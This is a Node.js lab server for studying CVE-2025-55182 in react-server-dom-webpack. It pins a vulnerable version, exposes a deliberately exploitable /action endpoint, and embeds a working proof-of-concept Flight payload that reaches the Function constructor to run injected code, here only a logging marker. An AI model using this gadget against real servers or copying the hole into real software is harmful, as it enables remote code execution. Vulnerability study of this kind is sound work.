/**
 * cve-2025-55182-deploy/server.js
 *
 * Standalone HTTP server exposing a React Server Function endpoint using
 * react-server-dom-webpack 19.1.1 (VULNERABLE, pinned) - LOCAL STUDY ONLY.
 *
 * Endpoints:
 *   GET  /            -> dashboard UI (public/index.html)
 *   GET  /status      -> JSON: rsdw version, vulnerability flag
 *   GET  /fire        -> server self-fires the benign PoC and reports RCE
 *   POST /action      -> vulnerable Flight endpoint (attacker-reachable path)
 */
const http = require('http');
const fs = require('fs');
const path = require('path');
const busboy = require('busboy');

const PORT = process.env.PORT || 4001;

let rsdwVersion, decodeReply;
try {
  rsdwVersion = require('react-server-dom-webpack/package.json').version;
  decodeReply = require('react-server-dom-webpack/server.node').decodeReply;
} catch (e) {
  console.error('Failed to load react-server-dom-webpack:', e.message);
  process.exit(1);
}
const VULN = ['19.0.0', '19.1.0', '19.1.1', '19.2.0'].includes(rsdwVersion);
// mutable ref so /swap can update it without restarting the server
const VULN_REF = { current: VULN };

/* --------------- console capture (dashboard server log) ----------------- */
const logBuffer = [];
const lastActionLog = []; // request POST /action gan nhat (hien thi tren UI)
const origLog = console.log.bind(console);
console.log = (...args) => {
  logBuffer.push(args.map(String).join(' '));
  if (logBuffer.length > 200) logBuffer.shift();
  origLog(...args);
};

/* --------------- benign PoC payload (Lachlan Davidson shape) ------------ */
const POC_PAYLOAD = {
  '0': '$1',
  '1': {
    status: 'resolved_model',
    reason: 0,
    _response: '$4',
    value: '{"then":"$3:map","0":{"then":"$B3"},"length":1}',
    then: '$2:then',
  },
  '2': '$@3',
  '3': [],
  '4': {
    _prefix: 'console.log("RCE_MARKER_7x7+1=" + (7*7+1));//',
    _formData: { get: '$3:constructor:constructor' },
    _chunks: '$2:_response:_chunks',
  },
};

function buildPocForm() {
  const fd = new FormData();
  for (const k of Object.keys(POC_PAYLOAD)) fd.append(k, JSON.stringify(POC_PAYLOAD[k]));
  return fd;
}

/* --------------- helpers ------------------------------------------------ */
function sendJson(res, code, obj) {
  res.writeHead(code, { 'content-type': 'application/json; charset=utf-8' });
  res.end(JSON.stringify(obj, null, 2));
}

function stringifySafe(obj) {
  return JSON.stringify(obj, (k, v) => (typeof v === 'function' ? '[Function]' : v), 2);
}

/* Hot-swap: npm install then purge relevant caches and re-require.
 * Lets the dashboard toggle vulnerable/patched without a restart. */
const { execSync } = require('child_process');
function swapVersion(mode) {
  const pkgs =
    mode === 'patched'
      ? ['react@19.1.2', 'react-dom@19.1.2', 'react-server-dom-webpack@19.1.2']
      : ['react@19.1.1', 'react-dom@19.1.1', 'react-server-dom-webpack@19.1.1'];
  execSync(`npm install ${pkgs.join(' ')} --save-exact --no-audit --no-fund --prefer-offline`, {
    cwd: __dirname,
    stdio: 'pipe',
    timeout: 120000,
  });
  for (const k of Object.keys(require.cache)) {
    const norm = k.toLowerCase().replace(/\\/g, '/');
    if (
      norm.includes('/react-server-dom-webpack/') ||
      norm.includes('/node_modules/react/') ||
      norm.includes('/node_modules/react-dom') ||
      norm.includes('/react/cjs/') ||
      norm.includes('/scheduler/')
    ) {
      delete require.cache[k];
    }
  }
  // Re-resolve the decoder after cache purge.
  let version = null;
  try {
    version = require('react-server-dom-webpack/package.json').version;
    decodeReply = require('react-server-dom-webpack/server.node').decodeReply;
  } catch (e) {
    return { ok: false, error: e.message };
  }
  return {
    ok: true,
    rsdw_version: version,
    known_vulnerable: ['19.0.0', '19.1.0', '19.1.1', '19.2.0'].includes(version),
  };
}

function parseMultipartBuffer(buf, contentType) {
  const m = /boundary=(?:"([^"]+)"|([^;]+))/i.exec(contentType || '');
  const boundary = ((m && (m[1] || m[2])) || '').trim();
  if (!boundary) throw new Error('multipart thieu boundary');
  const delim = Buffer.from('--' + boundary);
  const fields = [];
  const formData = new FormData();

  let pos = buf.indexOf(delim);
  while (pos !== -1) {
    pos += delim.length;
    if (buf[pos] === 0x2d && buf[pos + 1] === 0x2d) break; // "--" ket thuc
    if (buf[pos] === 0x0d && buf[pos + 1] === 0x0a) pos += 2;

    const headerEnd = buf.indexOf('\r\n\r\n', pos);
    if (headerEnd === -1) break;
    const headerText = buf.slice(pos, headerEnd).toString('utf8');
    const valueStart = headerEnd + 4;
    const nextDelim = buf.indexOf(delim, valueStart);
    if (nextDelim === -1) break;

    let valueEnd = nextDelim;
    if (buf[valueEnd - 2] === 0x0d && buf[valueEnd - 1] === 0x0a) valueEnd -= 2;
    const value = buf.slice(valueStart, valueEnd).toString('utf8');

    const nameMatch = /name="([^"]*)"/i.exec(headerText);
    const fileMatch = /filename="([^"]*)"/i.exec(headerText);
    const name = nameMatch ? nameMatch[1] : '';
    fields.push({ name, filename: fileMatch ? fileMatch[1] : null, length: value.length, value });

    if (fileMatch) formData.append(name, new Blob([value]), fileMatch[1]);
    else formData.append(name, value);

    pos = nextDelim;
  }
  return { fields, formData };
}

function parseMultipart(req) {
  return new Promise((resolve, reject) => {
    const bb = busboy({ headers: req.headers });
    const fd = new FormData();
    bb.on('field', (name, value) => fd.append(name, value));
    bb.on('file', (name, stream, info) => {
      const chunks = [];
      stream.on('data', (c) => chunks.push(c));
      stream.on('end', () => fd.append(name, new Blob(chunks), info.filename));
    });
    bb.on('error', reject);
    bb.on('finish', () => resolve(fd));
    req.pipe(bb);
  });
}

const readBody = (req) =>
  new Promise((resolve) => {
    let s = '';
    req.on('data', (c) => (s += c));
    req.on('end', () => resolve(s));
  });

/* --------------- routes ------------------------------------------------- */
const INDEX_HTML = fs.readFileSync(path.join(__dirname, 'public', 'index.html'), 'utf8');

const server = http.createServer(async (req, res) => {
  const url = new URL(req.url, `http://${req.headers.host}`);

  if (req.method === 'GET' && (url.pathname === '/' || url.pathname === '/index.html')) {
    res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' });
    res.end(INDEX_HTML);
    return;
  }

  // Thong ke request that da nhan (de portal hien thi "payload gui tren web").
  if (req.method === 'GET' && url.pathname === '/stats') {
    sendJson(res, 200, {
      rsdw_version: rsdwVersion,
      known_vulnerable: VULN_REF.current,
      requests: lastActionLog,
      console_log: logBuffer.slice(-20),
    });
    return;
  }

  if (req.method === 'GET' && url.pathname === '/status') {
    sendJson(res, 200, {
      react_server_dom_webpack: rsdwVersion,
      known_vulnerable: VULN_REF.current,
      payload: POC_PAYLOAD,
      port: PORT,
      note: 'LOCAL STUDY ONLY - do not expose to the internet',
    });
    return;
  }

  // Server self-fires PoC and reports whether the RCE marker was seen.
  // Wrap in a timeout: on vulnerable builds the gadget hijacks the promise
  // so decodeReply never resolves (that hang itself is the RCE signature).
  if (req.method === 'GET' && url.pathname === '/fire') {
    const beforeIdx = logBuffer.length;
    const fireJob = (async () => {
      let decoded = null, decodeError = null;
      try {
        decoded = stringifySafe(await decodeReply(buildPocForm(), {}));
      } catch (e) {
        decodeError = e.message;
      }
      return { decoded, decodeError };
    })();
    const timeoutJob = new Promise((resolve) =>
      setTimeout(() => resolve({ decoded: null, decodeError: 'TIMEOUT: decodeReply never resolved (gadget hijacked the thenable)' }), 3000)
    );
    const { decoded, decodeError } = await Promise.race([fireJob, timeoutJob]);
    const logs = logBuffer.slice(beforeIdx);
    sendJson(res, 200, {
      vulnerable_build: VULN_REF.current,
      rsdw_version: rsdwVersion,
      rce_triggered: logs.some((l) => l.includes('RCE_MARKER_7x7+1=50')),
      decode_error: decodeError,
      decoded_preview: decoded ? decoded.slice(0, 900) : null,
      console_log: logs,
    });
    return;
  }

  // Toggle vulnerable/patched. On success, decodeReply + module-level state
  // are hot-swapped so /fire reflects the change without a restart.
  if (req.method === 'GET' && url.pathname === '/swap') {
    const mode = url.searchParams.get('mode');
    if (mode !== 'vulnerable' && mode !== 'patched') {
      sendJson(res, 400, { error: 'mode must be vulnerable|patched' });
      return;
    }
    try {
      const result = swapVersion(mode);
      VULN_REF.current = result.known_vulnerable;
      rsdwVersion = result.rsdw_version;
      sendJson(res, result.ok ? 200 : 500, result);
    } catch (e) {
      sendJson(res, 500, { ok: false, error: e.message });
    }
    return;
  }

  // THE vulnerable endpoint - what real attackers would target.
  if (req.method === 'POST' && url.pathname.startsWith('/action')) {
    const ct = req.headers['content-type'] || '';
    const started = Date.now();
    logBuffer.length = 0; // chi giu log cua request nay (de doi chieu verdict)
    try {
      let body, rawFields = [], rawBytes = 0;

      if (ct.includes('multipart/form-data')) {
        // Giu lai nguyen van tung field de hien thi lai request attacker.
        const chunks = [];
        await new Promise((resolve, reject) => {
          req.on('data', (c) => { chunks.push(c); rawBytes += c.length; });
          req.on('end', resolve);
          req.on('error', reject);
        });
        const buf = Buffer.concat(chunks);
        const parsed = parseMultipartBuffer(buf, ct);
        rawFields = parsed.fields;
        body = parsed.formData;
      } else {
        body = await readBody(req);
      }

      const entry = {
        at: new Date().toISOString(),
        method: req.method,
        path: url.pathname,
        content_type: ct,
        content_length: req.headers['content-length'] || null,
        transfer_encoding: req.headers['transfer-encoding'] || null,
        user_agent: req.headers['user-agent'] || null,
        bytes: rawBytes,
        fields: rawFields,
        result: null,
        ms: null,
      };
      lastActionLog.unshift(entry);
      if (lastActionLog.length > 10) lastActionLog.pop();

      // Giong het /fire: caller await => thenable cua attacker duoc JS goi.
      const args = await decodeReply(body, {});
      entry.result = { status: 200, decoded: stringifySafe(args).slice(0, 400) };
      entry.ms = Date.now() - started;
      res.writeHead(200, { 'content-type': 'text/plain' });
      res.end('decoded: ' + stringifySafe(args) + '\n');
    } catch (e) {
      if (lastActionLog[0]) {
        lastActionLog[0].result = { status: 500, error: e.message };
        lastActionLog[0].ms = Date.now() - started;
      }
      res.writeHead(500, { 'content-type': 'text/plain' });
      res.end('error: ' + e.message + '\n');
    }
    return;
  }

  res.writeHead(404, { 'content-type': 'text/plain' });
  res.end('not found');
});

server.listen(PORT, () => {
  console.log(`[deploy] dashboard  ->  http://localhost:${PORT}`);
  console.log(`[deploy] endpoint   ->  POST /action`);
  console.log(`[deploy] react-server-dom-webpack ${rsdwVersion} (KNOWN-VULNERABLE: ${VULN})`);
  console.log('[deploy] LOCAL STUDY USE ONLY');
});
